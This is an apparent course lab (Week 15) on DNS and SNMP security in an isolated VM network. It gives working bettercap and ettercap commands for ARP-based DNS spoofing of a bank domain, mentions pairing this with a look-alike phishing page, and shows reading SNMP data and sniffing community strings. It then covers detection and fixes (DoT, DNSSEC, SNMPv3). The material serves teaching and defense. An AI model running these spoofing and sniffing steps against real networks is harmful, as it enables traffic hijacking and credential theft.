# Week 15 · DNS & protocol security — Lab

> [!IMPORTANT]
> **Start clean, even if you jumped straight to this week.**
> **You need:** The VM lab restored to the clean snapshot; sample files work without it.
> From the repo folder, list leftovers from any week, then remove them:
> ```bash
> bash tools/lab-reset.sh          # lists only
> bash tools/lab-reset.sh --yes    # removes what was listed
> ```
> **VMs:** in VirtualBox, restore each VM's clean snapshot (this discards changes made since the snapshot).

> 🚪 **Start here:** open [`visual-lesson.html`](visual-lesson.html) in a browser, or in VS Code with Microsoft's **Live Preview**. GitHub shows HTML as source, so use the animations below there. Every command with its flags: [`06-commands.md`](06-commands.md).

> Time: ~60–75 min. **⚠ RoE:** DNS spoofing redirects traffic — run it **only** on your host-only lab (`192.168.56.0/24`). The SNMP part is safe to reproduce in the disposable container too. Snapshot the VMs first.

You work **from Kali** (`192.168.56.10`), with victim Ubuntu `.30` and the lab resolver/gateway `.1`. Part B builds on Week 14's ARP MITM; Part D (SNMP) runs anywhere.

Banner convention:

```
▶ Kali 192.168.56.10  ⇒  target        |     ▶ on VICTIM/SERVER .30
```

---

## Contents

- [Goal & environment](#goal--environment)
- [Part A — See it: DNS is cleartext and unauthenticated](#part-a--see-it-dns-is-cleartext-and-unauthenticated)
- [Part B — Do it: spoof a name via the MITM](#part-b--do-it-spoof-a-name-via-the-mitm)
- [Part C — Chain it: encrypt DNS so the spoof fails](#part-c--chain-it-encrypt-dns-so-the-spoof-fails)
- [Part D — The management plane: SNMP leak → SNMPv3/NETCONF](#part-d--the-management-plane-snmp-leak--snmpv3netconf)
- [Cleanup](#cleanup)

---

## Goal & environment

**Goal:** forge a DNS answer to redirect a victim, then defeat it with encrypted DNS; then read a device's whole config over cleartext SNMP and lock it down with SNMPv3.

- **Attacker:** Kali `.10`. **Victim:** Ubuntu `.30`. **Resolver/gateway:** `.1`.
- **Tools:** `dig`, `bettercap`/`ettercap`/`dnsspoof`, `snmp`/`snmpd`, `tshark`, `scapy`.
- **Snapshots taken:** yes.

---

## Part A — See it: DNS is cleartext and unauthenticated

Resolve a name and watch the exchange:

```
▶ on VICTIM .30
dig bank.example.com                 # see the QUESTION and ANSWER sections, the TTL, and the resolver used
```

Now *see the packets* — and the lie an attacker would inject (prints only, sends nothing):

```
▶ Kali 192.168.56.10
python3 demo/craft_dns.py
```

**Verified output (the query):**

```
###[ DNS ]###
   id        = 4919            <- the 16-bit transaction ID an attacker must match
   qr        = 0  (query)
   \qd  \ qname = b'bank.example.com.'  qtype = A
```

The whole security problem is in two facts: the query rides **UDP/53 in cleartext**, and a response is accepted purely on **matching port + transaction ID + question**. Nothing proves the answer came from the real resolver.

---

## Part B — Do it: spoof a name via the MITM

### B1 · Get on-path (Week 14), then spoof the answer

Once you're the man-in-the-middle, you *see* the victim's query and just answer it with a lie. Modern all-in-one with **bettercap**:

```
▶ Kali 192.168.56.10  ⇒  victim .30
sudo bettercap -iface eth1
# inside bettercap:
> set arp.spoof.targets 192.168.56.30
> arp.spoof on                                   # MITM (Week 14)
> set dns.spoof.domains bank.example.com
> set dns.spoof.address 192.168.56.10            # answer with KALI's IP
> dns.spoof on
```

*(Classic alternative: `ettercap -T -M arp /192.168.56.30// -P dns_spoof`, with `bank.example.com A 192.168.56.10` in `/etc/ettercap/etter.dns`.)*

### B2 · Prove the redirect — before/after

> [!NOTE]
> A VirtualBox host-only `192.168.56.1` does not serve DNS by itself, so `dig` needs a resolver that answers. Without one, the "before" lookup fails; you can still study the race with `demo/samples/dns-spoof.pcap`.

```
▶ on VICTIM .30
dig +short bank.example.com          # BEFORE: the real IP (e.g. 93.184.216.34)
# ... with dns.spoof running ...
dig +short bank.example.com          # AFTER: 192.168.56.10  (KALI!) -- redirected
```

The victim now sends its "bank" traffic to **you**. Stand up a look-alike page on Kali and you have a credential-phishing trap — DNS spoofing is how the convincing redirect happens. (This is why the browser's TLS certificate check matters: a real cert for `bank.example.com` is what should make this fail loudly — unless the victim also ignores cert warnings.)

### B3 · Detect it

```
▶ Kali (or the victim)
sudo tcpdump -i eth1 -w dns.pcap udp port 53        # capture during the spoof
python3 demo/dns_monitor.py dns.pcap --resolver 192.168.56.1
# or try the provided sample:
python3 demo/dns_monitor.py demo/samples/dns-spoof.pcap --resolver 192.168.56.1
```

**Verified output (against the sample):**

```
=== 2 DNS answer(s) across 1 name(s) ===

FINDINGS:
  [SPOOF] bank.example.com resolved to CONFLICTING IPs ['192.168.56.10', '93.184.216.34']
          -- a forged answer raced the real one (cache poisoning).

name -> IPs:
  bank.example.com         ['192.168.56.10', '93.184.216.34']
```

**One name, two different IPs in one capture** is the poisoning signature — the forged answer racing the real one.

---

## Part C — Chain it: encrypt DNS so the spoof fails

![Cleartext DNS vs DoT/DoH vs DNSSEC — what each actually protects](img/dns-encryption.svg)

If the victim's DNS is **encrypted**, an on-path attacker can't read or forge it. Switch `.30` to **DNS over TLS** with systemd-resolved:

```
▶ on VICTIM .30
sudo mkdir -p /etc/systemd/resolved.conf.d
sudo tee /etc/systemd/resolved.conf.d/dot.conf >/dev/null <<'EOF'
[Resolve]
DNS=1.1.1.1
DNSOverTLS=yes
EOF
sudo systemctl restart systemd-resolved
resolvectl status | grep -i "over TLS"       # +DNSOverTLS
```

Now re-run the Part B spoof and capture: the queries go out as **TLS on port 853**, not cleartext 53 — `bettercap`'s `dns.spoof` has nothing to answer, and a capture shows encrypted bytes, not a readable question. **The on-path spoof is dead.**

**And DNSSEC — prove the answer is genuine:**

```
▶ on VICTIM .30
dig +dnssec cloudflare.com | grep -E 'flags:|RRSIG'   # look for the 'ad' (authenticated data) flag + RRSIG records
```

The **`ad`** flag means the resolver cryptographically validated the signature chain — tampering would fail validation. (DNSSEC proves *authenticity*; DoT/DoH add *confidentiality* — you want both.)

---

## Part D — The management plane: SNMP leak → SNMPv3/NETCONF

Your turf. We'll read a device's configuration over cleartext SNMP, then lock it down. (Runs on `.30`, or in the disposable container.)

### D1 · The leak — community `public` reads the whole MIB

```
▶ on SERVER .30
sudo apt-get install -y snmpd snmp
echo 'rocommunity public 192.168.56.0/24' | sudo tee /etc/snmp/snmpd.conf   # 127.0.0.1 here would make Kali's walk time out
printf 'sysLocation Server Room A\nsysContact admin@netmind.local\n' | sudo tee -a /etc/snmp/snmpd.conf
sudo systemctl restart snmpd
```
```
▶ Kali 192.168.56.10  ⇒  .30   (read it with the default community)
snmpwalk -v2c -c public 192.168.56.30 system
```

**Verified output:**

```
SNMPv2-MIB::sysDescr.0 = STRING: Linux ... x86_64
SNMPv2-MIB::sysContact.0 = STRING: admin@netmind.local
SNMPv2-MIB::sysName.0 = STRING: vm
SNMPv2-MIB::sysLocation.0 = STRING: Server Room A
```

With one guessed word you read the device's OS, admin contact, name and location — and on real gear, interfaces, routes, ARP tables, often far more. Now watch the "password" cross the wire:

```
▶ Kali   (sniff the SNMP request)
sudo tcpdump -i eth1 -w snmp.pcap udp port 161 &   # then run the snmpwalk again
tshark -r snmp.pcap -Y snmp -T fields -e snmp.community | sort -u
```

**Verified:** the capture yields `public` — the community string travels **in cleartext**. Anyone on-path (Week 13) reads it; a sniffed `private` would let them *rewrite* the config.

### D2 · The fix — SNMPv3 authPriv (authenticated + encrypted)

```
▶ on SERVER .30
sudo systemctl stop snmpd
echo 'createUser snmpadmin SHA "authP@ss123" AES "privP@ss123"' | sudo tee -a /var/lib/snmp/snmpd.conf
echo 'rouser snmpadmin authPriv' | sudo tee /etc/snmp/snmpd.conf        # drop the public community
sudo systemctl start snmpd
```
```
▶ Kali 192.168.56.10  ⇒  .30   (now you need a user + keys, and it's encrypted)
snmpget -v3 -l authPriv -u snmpadmin -a SHA -A 'authP@ss123' -x AES -X 'privP@ss123' 192.168.56.30 sysName.0
snmpget -v2c -c public 192.168.56.30 sysName.0          # the old way now FAILS (timeout)
```

**Verified contrast:** in an SNMPv3 `authPriv` capture, the payload (`Server Room A`) is **not visible** and there is **no community string** — it's encrypted, and reads require the user's keys. Same data, now authenticated and confidential. The `-v2c -c public` request gets nothing.

### D3 · The modern management plane + segmentation

- **Prefer NETCONF (over SSH, 830) / RESTCONF (over HTTPS)** — authenticated, encrypted and **NACM-gated** (Week 8) by design. This is the plane you built at scale; SNMPv1/2c should be retired or read-only-and-isolated.
- **Segment it:** put management on an **out-of-band** network or a locked-down VLAN with **ACLs**, so neither SNMP nor NETCONF is reachable from a user segment. Authentication *and* encryption *and* isolation.
- **Detect:** alert on SNMP from an unapproved source IP, and on DNS answers from unexpected resolvers (ship `dns_monitor` findings to the SIEM, Level 3).

---

## Cleanup

```bash
# Part B: stop bettercap (q), and on the victim: sudo ip neigh flush all   (clear ARP poisoning)
# Part C: revert resolved.conf.d/dot.conf if you want cleartext DNS back
# Part D: sudo systemctl stop snmpd   (or leave SNMPv3 configured)
# restore VM snapshots if anything feels stuck.
```

**You've done it** when you can: show a DNS query is cleartext/unauthenticated, spoof a name through the MITM and **detect** the conflicting-IP signature, make the spoof fail by switching the victim to **DoT**, read a device's MIB with `community public` and see that word on the wire, then lock it to **SNMPv3 authPriv** — and explain where NETCONF/RESTCONF + out-of-band management fit.
